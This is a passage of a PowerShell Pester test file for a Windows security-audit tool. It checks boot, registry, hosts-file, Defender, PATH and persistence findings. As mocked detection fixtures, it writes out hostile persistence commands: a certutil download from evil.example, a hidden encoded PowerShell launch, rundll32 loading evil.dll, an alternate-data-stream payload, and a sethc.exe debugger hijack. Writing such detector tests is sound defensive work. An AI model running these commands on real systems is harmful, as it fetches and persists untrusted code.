<#
    Behaviour corrected since 1.32.0, by area: what a check answers for a state that was judged wrong, what the
    registry and hosts readers do with odd content, and what a report or the window shows. Every read of the
    system is mocked, so the whole file runs without elevation and on any system with PowerShell and Pester 5.
#>
[Diagnostics.CodeAnalysis.SuppressMessageAttribute('PSUseDeclaredVarsMoreThanAssignments', '', Justification = 'Variables set in BeforeAll are used in It blocks')]
[Diagnostics.CodeAnalysis.SuppressMessageAttribute('PSReviewUnusedParameter', '', Justification = 'Mock bodies keep the signature of the function they stand for')]
param()

BeforeAll {
    $script:RepoRoot = Split-Path -Path $PSScriptRoot -Parent
    . (Join-Path $script:RepoRoot 'dist/Palisade.ps1') -EngineOnly
    Initialize-PlState
    function script:Get-TestTarget {
        param([string]$Id, [int]$Index = 0)
        return @(@((Get-PlCatalog).checks | Where-Object { $_.id -eq $Id })[0].targets)[$Index]
    }
    # Commands of Windows that a mock needs to stand for something.
    foreach ($c in @('Get-AuthenticodeSignature', 'Get-ScheduledTask')) {
        if (-not (Get-Command -Name $c -ErrorAction SilentlyContinue)) { Set-Item -Path ('function:script:' + $c) -Value { [CmdletBinding()] param([string]$LiteralPath) } }
    }
    function script:New-TestReg {
        param($Data, [string]$Type = 'DWord')
        [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = $Type; Data = $Data }
    }
}

Describe 'Boot options' {
    BeforeAll {
        function script:Get-TestBoot {
            param([hashtable]$Elements)
            $script:BootElements = $Elements
            Mock Get-PlSystemTool { 'bcdedit.exe' }
            Mock Invoke-PlNative { [pscustomobject]@{ ExitCode = 0; Output = [string[]]@('identifier {ab273281-f6d2-11ee-a660-b758ee04c5a4}') } }
            Mock Test-PlRegKey { $true }
            Mock Get-PlRegValue { $k = $Path.Substring($Path.Length - 8); if ($script:BootElements.ContainsKey($k)) { return , [byte[]]$script:BootElements[$k] }; return $null }
            return (Test-PlBcd -Check $null -Inventory $null)
        }
    }
    It 'fails when kernel debugging is on (KernelDebuggerEnabled, 260000a0)' {
        $r = Get-TestBoot -Elements @{ '260000a0' = @(1) }
        $r.Status | Should -Be 'Fail'
        $r.Current | Should -BeExactly 'debug = Yes'
    }
    It 'passes with detecthal on (DetectKernelAndHal, 26000010), which weakens nothing' {
        (Get-TestBoot -Elements @{ '26000010' = @(1) }).Status | Should -Be 'Pass'
    }
    It 'passes with kernel debugging recorded as off' {
        (Get-TestBoot -Elements @{ '260000a0' = @(0) }).Status | Should -Be 'Pass'
    }
}

Describe 'Values the baseline transcription compared the wrong way' {
    It '<Id> with <Value> is <Want>' -ForEach @(
        @{ Id = 'MSB-10998'; Value = 0; Want = 'Pass' }
        @{ Id = 'MSB-10998'; Value = 1; Want = 'Fail' }
        @{ Id = 'MSB-10972'; Value = 1; Want = 'Pass' }
        @{ Id = 'MSB-10972'; Value = 2; Want = 'Fail' }
        @{ Id = 'MSB-10972'; Value = 0; Want = 'Fail' }
    ) {
        Test-PlTargetPass -Target (Get-TestTarget -Id $Id) -State (New-TestReg -Data $Value) | Should -Be $Want
    }
}

Describe 'Hardened UNC paths' {
    It '<Want> for "<Value>"' -ForEach @(
        @{ Value = 'RequireMutualAuthentication=1, RequireIntegrity=1'; Want = 'Pass' }
        @{ Value = 'RequireIntegrity=1,RequireMutualAuthentication=1'; Want = 'Pass' }
        @{ Value = 'requiremutualauthentication = 1 , REQUIREINTEGRITY=1, RequirePrivacy=1'; Want = 'Pass' }
        @{ Value = 'RequireMutualAuthentication=1, RequireIntegrity=1, RequirePrivacy=0'; Want = 'Pass' }
        @{ Value = 'RequireMutualAuthentication=1'; Want = 'Fail' }
        @{ Value = 'RequireMutualAuthentication=1, RequireIntegrity=0, RequirePrivacy=1'; Want = 'Fail' }
        @{ Value = 'RequireMutualAuthentication=1, RequireIntegrity=1, RequireIntegrity=0'; Want = 'Fail' }
        @{ Value = 'RequireMutualAuthentication=10, RequireIntegrity=1'; Want = 'Fail' }
        @{ Value = 'XRequireMutualAuthentication=1, RequireIntegrity=1'; Want = 'Fail' }
        @{ Value = 'RequireMutualAuthentication=1; RequireIntegrity=1'; Want = 'Fail' }
        @{ Value = ''; Want = 'Fail' }
    ) {
        Test-PlTargetPass -Target (Get-TestTarget -Id 'NET-UNCHARDEN') -State (New-TestReg -Data $Value -Type 'String') | Should -Be $Want
    }
    It 'still compares other text whole' {
        $t = Get-TestTarget -Id 'EXEC-SCRIPTASSOC'
        Test-PlTargetPass -Target $t -State (New-TestReg -Data $t.rec -Type 'ExpandString') | Should -Be 'Pass'
        Test-PlTargetPass -Target $t -State (New-TestReg -Data ($t.rec + ', a=1') -Type 'ExpandString') | Should -Be 'Fail'
    }
}

Describe 'Account lockout duration' {
    It '<Want> for <Value> minutes' -ForEach @(
        @{ Value = 15; Want = 'Pass' }, @{ Value = 14; Want = 'Fail' }, @{ Value = 1; Want = 'Fail' }
        @{ Value = 0; Want = 'Pass' }, @{ Value = -1; Want = 'Pass' }, @{ Value = 99999; Want = 'Pass' }
    ) {
        $t = Get-TestTarget -Id 'ACCT-LOCKOUT' -Index 1
        $t.key | Should -Be 'LockoutDuration'
        Test-PlTargetPass -Target $t -State ([pscustomobject]@{ Exists = $true; Value = $Value }) | Should -Be $Want
    }
    It 'does not read a reset window of 0 as the longest one' {
        Test-PlTargetPass -Target (Get-TestTarget -Id 'ACCT-LOCKOUT' -Index 2) -State ([pscustomobject]@{ Exists = $true; Value = 0 }) | Should -Be 'Fail'
    }
}

Describe 'A registry key with a value whose data does not fit its type' {
    BeforeEach {
        $script:Vals = [ordered]@{ OneDrive = @('String', 'C:\a.exe'); Odd = @('DWord', [byte[]]@(1, 2, 3)); Wide = @('DWord', [long]8589934592); Evil = @('String', 'C:\Users\Public\e.exe'); Num = @('DWord', 7) }
        $key = [pscustomobject]@{}
        $key | Add-Member -MemberType ScriptMethod -Name GetValueNames -Value { @($script:Vals.Keys) }
        $key | Add-Member -MemberType ScriptMethod -Name GetValueKind -Value { param($n) $script:Vals[$n][0] }
        $key | Add-Member -MemberType ScriptMethod -Name GetValue -Value { param($n, $d, $o) $x = $script:Vals[$n][1]; if ($x -is [byte[]]) { return , $x }; return $x }
        $script:FakeKey = $key
        Mock Open-PlRegKey { @{ Base = $null; Key = $script:FakeKey; Own = $false } }
        Mock Close-PlRegKey { return }
    }
    It 'lists every value and says that the key was not read in full' {
        $before = [int]$script:Pl.RegUnreadCount
        $v = @(Get-PlRegValues -Path 'HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run')
        $v.Name | Should -Be @('OneDrive', 'Odd', 'Wide', 'Evil', 'Num')
        $v[1].Type | Should -Be 'Unknown'
        $v[1].Data | Should -BeExactly ([Convert]::ToBase64String([byte[]]@(1, 2, 3)))
        $v[3].Data | Should -BeExactly 'C:\Users\Public\e.exe'
        $v[4].Data | Should -Be 7
        $v[4].Data | Should -BeOfType [int]
        [int]$script:Pl.RegUnreadCount | Should -Be ($before + 2)
    }
}

Describe 'The hosts file' {
    It 'shows the line that redirects a Microsoft name first, however long the block list is' {
        $script:HostLines = [string[]]@(@(1..200 | ForEach-Object { '0.0.0.0 ad{0}.example{0}.net' -f $_ }) + '203.0.113.9 windowsupdate.microsoft.com')
        Mock Get-PlHostsEntries { ConvertFrom-PlHosts -Lines $script:HostLines }
        $r = Test-PlHostsFile -Check $null -Inventory $null
        $r.Status | Should -Be 'Fail'
        $r.Current | Should -BeExactly '201 entries; 1 redirect security/Microsoft domains'
        $lines = $r.Detail -split "`r`n"
        $lines[0] | Should -BeExactly '203.0.113.9 windowsupdate.microsoft.com'
        $lines.Count | Should -Be 31
        $lines[30] | Should -BeExactly '... and 171 more'
    }
    It 'reads the names of a line as it always did' {
        $e = @(ConvertFrom-PlHosts -Lines @("  10.0.0.1`ta.example  b.example # note", '# only a note', '10.0.0.2', '10.0.0.3 c'))
        $e.Count | Should -Be 2
        $e[0].Names | Should -Be @('a.example', 'b.example')
        $e[0].Line | Should -BeExactly "10.0.0.1`ta.example  b.example # note"
        , $e[1].Names | Should -BeOfType [array]
        $e[1].Names[0] | Should -BeExactly 'c'
    }
}

Describe 'Which antivirus runs' {
    It '<Label>' -ForEach @(
        @{ Label = 'passes without a running mode when Defender says it protects'; Status = @{ AntivirusEnabled = $true; RealTimeProtectionEnabled = $true }; Want = 'Pass' }
        @{ Label = 'warns without a running mode when real-time protection is off'; Status = @{ AntivirusEnabled = $true; RealTimeProtectionEnabled = $false }; Want = 'Warn' }
        @{ Label = 'warns without a running mode and without an answer'; Status = @{}; Want = 'Warn' }
        @{ Label = 'does not let protection being on stand in for passive mode'; Status = @{ AMRunningMode = 'Passive Mode'; AntivirusEnabled = $true; RealTimeProtectionEnabled = $true }; Want = 'Warn' }
        @{ Label = 'passes in the normal running mode'; Status = @{ AMRunningMode = 'Normal' }; Want = 'Pass' }
    ) {
        function script:Get-CimInstance { }
        Mock Get-CimInstance { @() }
        $script:MpNow = [pscustomobject]$Status
        Mock Get-PlMpStatus { $script:MpNow }
        (Test-PlDefenderActive -Check $null -Inventory $null).Status | Should -Be $Want
    }
}

Describe 'Machine PATH folders that do not exist' {
    BeforeAll {
        # What is there, and what standard users may create something in.
        $script:There = @('C:\', 'C:\Windows', 'C:\Windows\System32', 'C:\Program Files')
        $script:Open = @('C:\')
        Mock Test-PlOnDisk { $script:There -contains $Path }
        Mock Test-PlUserWritable { $script:Open -contains $Path }
        Mock Get-PlUniqueStrings { return , [string[]]$script:PathNow }
    }
    It 'fails for one that a standard user can create' {
        $script:PathNow = @('C:\Windows\System32', 'C:\OldTool\bin')
        $r = Test-PlPathAcl -Check $null -Inventory $null
        $r.Status | Should -Be 'Fail'
        $r.Current | Should -BeExactly '1 missing PATH folder(s) that standard users can create'
        $r.Detail | Should -BeLike 'C:\OldTool\bin *create it in C:\)'
    }
    It 'passes for one under a protected folder, on a drive that is not there, or on a share, and names them' {
        $script:PathNow = @('C:\Windows\System32', 'C:\Program Files\Gone\bin', 'X:\tools', '\\server\share\bin')
        $r = Test-PlPathAcl -Check $null -Inventory $null
        $r.Status | Should -Be 'Pass'
        $r.Current | Should -BeExactly '1 machine PATH folders checked; none user-writable; 1 more on another computer, not checked; 2 more do not exist'
        ($r.Detail -split "`r`n").Count | Should -Be 3
        $r.Detail | Should -BeLike '*\\server\share\bin  (on another computer; it was not opened*' -Because 'it may well exist'
    }
    It 'reads as before when every folder is there' {
        $script:PathNow = @('C:\Windows\System32', 'C:\Windows')
        $r = Test-PlPathAcl -Check $null -Inventory $null
        $r.Status | Should -Be 'Pass'
        $r.Current | Should -BeExactly '2 machine PATH folders checked; none user-writable'
    }
}

Describe 'A Startup folder reached through a link' {
    BeforeEach {
        $script:Links = @(); $script:Trusted = @('C:\', 'C:\Users', 'C:\Users\bob', 'C:\Users\bob\AppData'); $script:Writable = @()
        Mock Test-PlLinkedFolder { $script:Links -contains $Path }
        Mock Test-PlTrustedOwner { $script:Trusted -contains $Path }
        Mock Test-PlUserWritable { $script:Writable -contains $Path }
        Mock Get-PlProfileDirs { 'C:\Users\bob' }
        Mock Get-PlStartupFolders { 'C:\Users\bob\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup' }
        $script:File = 'C:\Users\bob\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\a.lnk'
    }
    It 'allows a folder without a link on the way' { Get-PlStartupFileRefusal -Path $script:File | Should -BeNullOrEmpty }
    It 'refuses when <Link> is a link, whoever owns the folder it points at' -ForEach @(
        @{ Link = 'C:\Users\bob\AppData' }
        @{ Link = 'C:\Users\bob\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup' }
        @{ Link = 'C:\Users\bob\AppData\Roaming' }
        @{ Link = 'C:\Users\bob' }
    ) {
        $script:Links = @($Link)
        Get-PlStartupFileRefusal -Path $script:File | Should -BeLike ($Link + ' is a link to another folder*')
        { Set-PlStartupFileState -Path $script:File -Desired ([pscustomobject]@{ State = 'Present'; Sha256 = ('a' * 64) }) } | Should -Throw '*is a link to another folder*'
    }
    It 'follows a link an administrator made, as C:\Users moved to another drive is' {
        $script:Links = @('C:\Users')
        Get-PlStartupFileRefusal -Path $script:File | Should -BeNullOrEmpty
    }
    It 'refuses a link where standard users can write, or in a folder that is not an administrator''s' {
        $script:Links = @('C:\Users'); $script:Writable = @('C:\')
        Get-PlStartupFileRefusal -Path $script:File | Should -BeLike 'C:\Users is a link to another folder*'
        $script:Writable = @(); $script:Trusted = @()
        Get-PlStartupFileRefusal -Path $script:File | Should -BeLike 'C:\Users is a link to another folder*'
    }
    It 'refuses when it cannot tell' {
        Mock Test-PlLinkedFolder { throw 'no' }
        Get-PlStartupFileRefusal -Path $script:File | Should -BeLike 'Palisade could not tell*'
    }
}

Describe 'A firewall rule read as a number' {
    It 'reads <Raw> as <Want>' -ForEach @(@{ Raw = 1; Want = $true }, @{ Raw = 2; Want = $false }, @{ Raw = 'True'; Want = $true }, @{ Raw = 'False'; Want = $false }) {
        $script:RuleNow = [pscustomobject]@{ Name = 'x'; Enabled = $Raw }
        Mock Get-PlExactFwRule { $script:RuleNow }
        (Get-PlFwRuleState -Name 'x').Enabled | Should -Be $Want
    }
}

Describe 'What a command line runs, against the model (tests/asep_harness.py)' {
    BeforeAll {
        $script:Lines = ConvertFrom-PlJson -Json (Get-Content -Raw -LiteralPath (Join-Path $PSScriptRoot 'asep_corpus.json'))
        # The files of Windows the lines rely on, as on_disk of the model; Join-Path would write slashes elsewhere.
        function script:Test-ModelDisk {
            param([string]$Path)
            return ($Path.Replace('/', '\') -match '^(?i)C:\\Windows\\(?:(?:System32|SysWOW64)\\(?:regsvr32|rundll32|cmd|mshta|wscript)|explorer)\.exe$')
        }
        $script:OldRoot = $env:SystemRoot
        $env:SystemRoot = 'C:\Windows'
    }
    AfterAll { $env:SystemRoot = $script:OldRoot }
    BeforeEach {
        Mock Test-PlOnDisk { Test-ModelDisk -Path $Path }
        Mock Resolve-PlBarePath {
            if (-not $Path -or $Path.Contains('\')) { return $Path }
            $n = $Path
            if ($n -notmatch '\.[A-Za-z0-9]{2,4}$') { $n += '.exe' }
            foreach ($d in @('C:\Windows\System32\', 'C:\Windows\')) { if (Test-ModelDisk -Path ($d + $n)) { return ($d + $n) } }
            return $Path
        }
    }
    It 'finds the program of every line as the model does' {
        $list = @($script:Lines.programs)
        $list.Count | Should -BeGreaterThan 20
        foreach ($c in $list) { Get-PlExecutablePath -Command ([string]$c.cmd) | Should -BeExactly ([string]$c.expect) -Because $c.cmd }
    }
    It 'finds the payload of every line as the model does' {
        $list = @($script:Lines.payloads)
        $list.Count | Should -BeGreaterThan 20
        foreach ($c in $list) { Get-PlPayloadPath -Command ([string]$c.cmd) -Program ([string]$c.program) | Should -BeExactly ([string]$c.expect) -Because $c.cmd }
    }
    It 'reads <Path> as <Want>' -ForEach @(
        @{ Path = 'C:\Windows\System32\cmd.exe'; Want = 'C:\Windows\System32\cmd.exe' }
        @{ Path = 'C:\a\..\..\..\b.exe'; Want = 'C:\b.exe' }
        @{ Path = 'C:\Program Files\a..b\c.exe'; Want = 'C:\Program Files\a..b\c.exe' }
        @{ Path = 'C:\Users\a\.ssh\id.exe'; Want = 'C:\Users\a\.ssh\id.exe' }
        @{ Path = '\\?\UNC\srv\share\x.exe'; Want = '\\srv\share\x.exe' }
        @{ Path = '\\?\GLOBALROOT\Device\Mup\srv\x.exe'; Want = '\\?\GLOBALROOT\Device\Mup\srv\x.exe' }
        @{ Path = 'https://host/a/../b.js'; Want = 'https://host/a/../b.js' }
        @{ Path = ''; Want = '' }
    ) {
        ConvertTo-PlPlainPath -Path $Path | Should -BeExactly $Want
    }
}

Describe 'A path on another computer is rated and not opened (T1187)' {
    It 'does not look at <Path>' -ForEach @(
        @{ Path = '\\srv\share\x.exe' }, @{ Path = '//srv/share/x.exe' }, @{ Path = '\\?\UNC\srv\share\x.exe' }, @{ Path = '\\?\GLOBALROOT\Device\Mup\srv\share\x.exe' }, @{ Path = '\/srv\share\x.exe' }
    ) {
        Mock Get-AuthenticodeSignature { throw 'opened' }
        Test-PlNetworkPath -Path $Path | Should -BeTrue
        Get-PlSigKey -Path $Path | Should -BeNullOrEmpty
        $s = Get-PlSignatureInfo -Path $Path
        $s.Origin | Should -Be 'Unknown'
        $s.Status | Should -Be 'NotOpened'
        Should -Invoke Get-AuthenticodeSignature -Times 0 -Exactly
    }
    It 'opens <Path>' -ForEach @(@{ Path = 'C:\Windows\explorer.exe' }, @{ Path = '\\?\C:\Windows\explorer.exe' }, @{ Path = 'Z:\tools\x.exe' }) {
        Test-PlNetworkPath -Path $Path | Should -BeFalse
    }
    It 'keeps the weight of the network folder and says that the file was not opened' {
        $it = New-PlInvItem -Kind 'Autorun' -Name 'x' -Path '\\srv\share\x.exe' -Command '\\srv\share\x.exe' -Location 'HKCU'
        Measure-PlInvItem -Item $it -Persistence
        $it.Score | Should -BeGreaterOrEqual 15
        ($it.ReasonList -join ';') | Should -Match 'was not opened'
        ($it.ReasonList -join ';') | Should -Match 'a network path'
    }
}

Describe 'A program of Windows that starts something else' {
    BeforeEach {
        Mock Get-PlSignatureInfo {
            $o = 'Missing'
            if ($Path -match '^(?i)C:\\Windows\\') { $o = 'Windows' } elseif ($Path -match 'evil') { $o = 'Unsigned' } elseif ($Path -match 'vendor') { $o = 'ThirdParty' }
            [pscustomobject]@{ Origin = $o; Signer = ''; Status = ''; Company = '' }
        }
    }
    It 'default Windows is <Default> for: <Cmd>' -ForEach @(
        @{ Exe = 'C:\Windows\System32\cmd.exe'; Cmd = 'cmd.exe /c C:\Users\Public\evil.exe'; Default = $false }
        @{ Exe = 'C:\Windows\System32\rundll32.exe'; Cmd = 'rundll32.exe C:\ProgramData\evil.dll,Run'; Default = $false }
        @{ Exe = 'C:\Windows\System32\rundll32.exe'; Cmd = 'rundll32.exe "C:\Program Files\vendor\v.dll",Run'; Default = $false }
        @{ Exe = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'; Cmd = 'powershell.exe -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA'; Default = $false }
        @{ Exe = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'; Cmd = 'powershell.exe -w hidden -c "calc"'; Default = $false }
        @{ Exe = 'C:\Windows\System32\certutil.exe'; Cmd = '"C:\Windows\System32\certutil.exe" -urlcache -f http://evil.example/a C:\Windows\System32\a.dll'; Default = $false }
        @{ Exe = 'C:\Windows\explorer.exe'; Cmd = 'explorer.exe C:\Users\Public\evil.exe'; Default = $false }
        @{ Exe = 'C:\Windows\System32\svchost.exe'; Cmd = 'C:\Windows\System32\svchost.exe -k netsvcs -p'; Default = $true }
        @{ Exe = 'C:\Windows\System32\msiexec.exe'; Cmd = 'C:\Windows\System32\msiexec.exe /V'; Default = $true }
        @{ Exe = 'C:\Windows\System32\rundll32.exe'; Cmd = 'rundll32.exe C:\Windows\System32\PcaSvc.dll,PcaPatchSdbTask'; Default = $true }
        @{ Exe = 'C:\Windows\System32\cmd.exe'; Cmd = 'cmd.exe /d /c C:\Windows\System32\silcollector.cmd publish'; Default = $true }
        @{ Exe = 'C:\Windows\explorer.exe'; Cmd = 'C:\Windows\explorer.exe /factory,{75dff2b7-6936-4c06-a8bb-676a7b00b24b} -Embedding'; Default = $true }
        @{ Exe = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'; Cmd = 'powershell.exe -ExecutionPolicy Unrestricted -NonInteractive -NoProfile -WindowStyle Hidden "& C:\Windows\System32\WindowsPowerShell\v1.0\Modules\SmbShare\DisableUnusedSmb1.ps1 -Scenario Client"'; Default = $true }
    ) {
        $it = New-PlInvItem -Kind 'Service' -Name 'x' -Path $Exe -Command $Cmd -Location 'x'
        Measure-PlInvItem -Item $it -Persistence
        Test-PlDefaultWindows -Item $it | Should -Be $Default
        if (-not $Default -and $Cmd -notmatch 'vendor') { $it.Score | Should -BeGreaterOrEqual 15 }
    }
    It 'rates a program in an alternate data stream' {
        $it = New-PlInvItem -Kind 'Autorun' -Name 'x' -Path 'C:\Windows\System32\rundll32.exe' -Command 'rundll32.exe "C:\Windows\notes.txt:evil.dll",Run' -Location 'x'
        Measure-PlInvItem -Item $it -Persistence
        ($it.ReasonList -join ';') | Should -Match 'alternate data stream'
        $it.Score | Should -BeGreaterOrEqual 35
    }
}

Describe 'Startup entries, services and tasks' {
    BeforeEach {
        Initialize-PlState
        Mock Get-PlSignatureInfo {
            $o = 'Missing'
            if ($Path -match '^(?i)C:\\Windows\\') { $o = 'Windows' } elseif ($Path -match 'evil') { $o = 'Unsigned' } elseif ($Path -match 'vendor') { $o = 'ThirdParty' }
            [pscustomobject]@{ Origin = $o; Signer = ''; Status = ''; Company = '' }
        }
        Mock Invoke-PlSignaturePrefetch { return }
        Mock Resolve-PlBarePath { $Path }
        Mock Test-PlOnDisk { $false }
        Mock Get-PlUnlistedServices { return }
        Mock Test-PlServiceAclChecked { $false }
        Mock Get-PlHiddenTaskItems { return }
        Mock Add-PlWritableChecks { return }
    }
    It 'reports a service that runs a program through cmd.exe' {
        Mock Get-PlServiceTable { @{ X = [pscustomobject]@{ Name = 'x'; DisplayName = 'X'; PathName = 'C:\Windows\System32\cmd.exe /c C:\Users\Public\evil.exe'; StartMode = 'Auto'; State = 'Stopped'; StartName = 'LocalSystem'; ProcessId = 0 } } }
        $it = @(Get-PlInvServices)[0]
        $it.FindingText | Should -Match 'PERS-SERVICES'
        $it.NonDefault | Should -BeTrue
        $it.Actions[0].Note | Should -Not -Match 'Windows component'
    }
    It 'does not report the Windows Installer service' {
        Mock Get-PlServiceTable { @{ X = [pscustomobject]@{ Name = 'msiserver'; DisplayName = 'Windows Installer'; PathName = 'C:\Windows\System32\msiexec.exe /V'; StartMode = 'Manual'; State = 'Stopped'; StartName = 'LocalSystem'; ProcessId = 0 } } }
        $it = @(Get-PlInvServices)[0]
        $it.FindingText | Should -BeNullOrEmpty
        $it.NonDefault | Should -BeFalse
    }
    It 'reports a task in the Microsoft folder that runs a script through a Windows program, and not one of Windows' {
        Mock Get-ScheduledTask {
            foreach ($t in @(@{ N = 'Bad'; E = 'C:\Windows\System32\wscript.exe'; A = '//B C:\ProgramData\evil.vbs' }, @{ N = 'Pca'; E = 'C:\Windows\System32\rundll32.exe'; A = 'C:\Windows\System32\PcaSvc.dll,PcaPatchSdbTask' })) {
                [pscustomobject]@{
                    TaskPath = '\Microsoft\Windows\X\'; TaskName = $t.N; State = 'Ready'; Author = 'Microsoft'
                    Principal = [pscustomobject]@{ UserId = 'SYSTEM'; GroupId = ''; RunLevel = 'Highest' }
                    Settings = [pscustomobject]@{ Hidden = $false }
                    Actions = @([pscustomobject]@{ Execute = $t.E; Arguments = $t.A; WorkingDirectory = '' })
                }
            }
        }
        $r = @(Get-PlInvTasks)
        @($r | Where-Object { $_.Name -like '*Bad' })[0].FindingText | Should -Match 'PERS-TASKS'
        @($r | Where-Object { $_.Name -like '*Pca' })[0].FindingText | Should -BeNullOrEmpty
    }
    It 'finds a task program named without a folder in the working directory of the task' {
        Mock Test-PlOnDisk { $Path -eq 'C:\Users\Public\evil.exe' }
        (Get-PlTaskActionCommand -Action ([pscustomobject]@{ Execute = 'evil'; Arguments = '/s'; WorkingDirectory = 'C:/Users/Public/' })).Exe | Should -BeExactly 'C:\Users\Public\evil.exe'
        (Get-PlTaskActionCommand -Action ([pscustomobject]@{ Execute = 'other.exe'; Arguments = ''; WorkingDirectory = '\\srv\share' })).Exe | Should -BeExactly 'other.exe'
    }
    It 'finds a program named without a folder in PATH and rates the folder it is in' {
        Mock Get-PlRegValue { if ($Path -eq 'HKCU\Environment') { return 'C:\Users\a\AppData\Local\Microsoft\WindowsApps;\\srv\share' }; return $Default }
        Mock Test-PlOnDisk { $Path -eq 'C:\Users\a\AppData\Local\Microsoft\WindowsApps\evil.exe' }
        $it = New-PlInvItem -Kind 'Autorun' -Name 'x' -Path 'evil.exe' -Command 'evil.exe' -Location 'x'
        Measure-PlInvItem -Item $it -Persistence
        $it.Path | Should -BeExactly 'C:\Users\a\AppData\Local\Microsoft\WindowsApps\evil.exe'
        $it.PathClass | Should -Be 'UserAppData'
        $it.Origin | Should -Be 'Unsigned'
        Should -Invoke Test-PlOnDisk -Times 0 -Exactly -ParameterFilter { $Path -like '\\srv*' }
    }
    It 'does not judge the alias of a Store app by its signature and folder' {
        Mock Get-PlRegValue { if ($Path -eq 'HKCU\Environment') { return 'C:\Users\a\AppData\Local\Microsoft\WindowsApps' }; return $Default }
        Mock Test-PlOnDisk { $Path -eq 'C:\Users\a\AppData\Local\Microsoft\WindowsApps\winget.exe' }
        Mock Test-PlAppAlias { $true }
        $it = New-PlInvItem -Kind 'Task' -Name 'x' -Path 'winget.exe' -Command 'winget.exe upgrade --all' -Location 'x'
        Measure-PlInvItem -Item $it -Persistence
        $it.Score | Should -Be 0
        $it.Path | Should -BeExactly 'winget.exe'
        ($it.ReasonList -join ' ') | Should -Match 'the alias of a Store app'
    }
    It 'takes only an empty file with a reparse point in WindowsApps for such an alias' {
        Test-PlAppAlias -Path 'C:\Users\Public\winget.exe' | Should -BeFalse
        Test-PlAppAlias -Path 'C:\Users\a\AppData\Local\Microsoft\WindowsApps\winget.exe' | Should -BeFalse -Because 'there is no such file here'
    }
    It 'says that a program named without a folder was found nowhere' {
        Mock Get-PlRegValue { $Default }
        $it = New-PlInvItem -Kind 'Autorun' -Name 'x' -Path 'gone.exe' -Command 'gone.exe' -Location 'x'
        Measure-PlInvItem -Item $it -Persistence
        $it.Score | Should -Be 10
        $it.Path | Should -BeExactly 'gone.exe'
    }
    It 'reads a Run value for the user whose settings it is, and leaves a Startup file that is switched off without a finding' {
        $dir = Join-Path $TestDrive 'Startup'
        $null = New-Item -ItemType Directory -Path $dir -Force
        foreach ($n in @('off.bat', 'on.bat')) { [System.IO.File]::WriteAllText((Join-Path $dir $n), 'x') }
        Mock Get-PlUserFolder { $dir }
        Mock Get-PlStartupFolders { $dir }
        Mock Get-PlStartupFileRefusal { '' }
        Mock Expand-PlEnv { ([string]$Text).Replace('%APPDATA%', 'C:\Users\person\AppData\Roaming') }
        Mock Get-PlRegValues {
            if ($Path -eq 'HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run') { return [pscustomobject]@{ Name = 'V'; Type = 'ExpandString'; Data = '%APPDATA%\evil.exe'; Expanded = 'C:\Users\admin\AppData\Roaming\evil.exe' } }
            if ($Path -like 'HKCU*StartupApproved\StartupFolder') { return [pscustomobject]@{ Name = 'off.bat'; Type = 'Binary'; Data = [Convert]::ToBase64String([byte[]]@(3, 0, 0, 0)); Expanded = '' } }
        }
        $r = @(Get-PlInvAutoruns)
        @($r | Where-Object Name -eq 'V')[0].Path | Should -BeExactly 'C:\Users\person\AppData\Roaming\evil.exe'
        $off = @($r | Where-Object Name -eq 'off.bat')[0]
        $off.State | Should -Match 'disabled'
        $off.FindingText | Should -BeNullOrEmpty
        @($r | Where-Object Name -eq 'on.bat')[0].FindingText | Should -Match 'PERS-RUNKEYS'
    }
}

Describe 'Registrations that redirect a program or a class' {
    BeforeAll {
        # Elsewhere there is no drive C: for Join-Path to look at.
        if ($env:OS -ne 'Windows_NT') { Set-Item -Path 'function:script:Join-Path' -Value { param([string]$Path, [string]$ChildPath) return ($Path.TrimEnd('\') + '\' + $ChildPath) } }
    }
    AfterAll { if (Test-Path -LiteralPath 'function:Join-Path') { Remove-Item -LiteralPath 'function:Join-Path' } }
    BeforeEach {
        Initialize-PlState
        $script:World = @{}
        Mock Get-PlSignatureInfo { [pscustomobject]@{ Origin = 'Unsigned'; Signer = ''; Status = ''; Company = '' } }
        Mock Get-PlRegState { $v = $script:World[($Path + '|' + $Name)]; [pscustomobject]@{ Exists = ($null -ne $v); KeyExists = $true; Type = 'String'; Data = $v } }
        Mock Get-PlRegValue { $v = $script:World[($Path + '|' + $Name)]; if ($null -eq $v) { return $Default }; return $v }
        Mock Get-PlRegValues { return }
        Mock Get-PlRegSubKeyNames {
            $p = $Path + '\'
            @($script:World.Keys | Where-Object { $_.StartsWith($p, [StringComparison]::OrdinalIgnoreCase) } | ForEach-Object { ($_.Substring($p.Length) -split '[\\|]')[0] } | Sort-Object -Unique)
        }
        Mock Test-PlRegKey { $p = $Path; @($script:World.Keys | Where-Object { $_.StartsWith($p + '\', [StringComparison]::OrdinalIgnoreCase) -or $_.StartsWith($p + '|', [StringComparison]::OrdinalIgnoreCase) }).Count -gt 0 }
        Mock Get-PlInvWmiSubscriptions { return }
        Mock Get-PlWatchedItems { return }
        Mock Get-PlNetworkProviderItems { return }
        Mock Resolve-PlBarePath { $Path }
    }
    It 'reads the debugger of a filter under Image File Execution Options, and only with UseFilter on' {
        $k = 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\'
        $script:World = @{
            ($k + 'sethc.exe|UseFilter') = 1; ($k + 'sethc.exe\f1|FilterFullPath') = 'C:\Windows\System32\sethc.exe'; ($k + 'sethc.exe\f1|Debugger') = 'C:\Users\Public\evil.exe'
            ($k + 'calc.exe\f1|Debugger') = 'C:\Users\Public\evil.exe'
        }
        $r = @(@(Get-PlInvPersistence) | Where-Object { $_.Name -like 'IFEO debugger*' })
        $r.Count | Should -Be 1
        $r[0].Name | Should -BeExactly 'IFEO debugger for C:\Windows\System32\sethc.exe'
        $r[0].FindingText | Should -Match 'PERS-ACCESSIBILITY'
        $r[0].Actions[0].Target.path | Should -BeExactly ($k + 'sethc.exe\f1')
        Test-PlInvAllowed -Path ($k + 'sethc.exe\f1') -Name 'Debugger' | Should -BeTrue
    }
    It 'leaves only the checks of an Image File Execution Options key it may not read unanswered' {
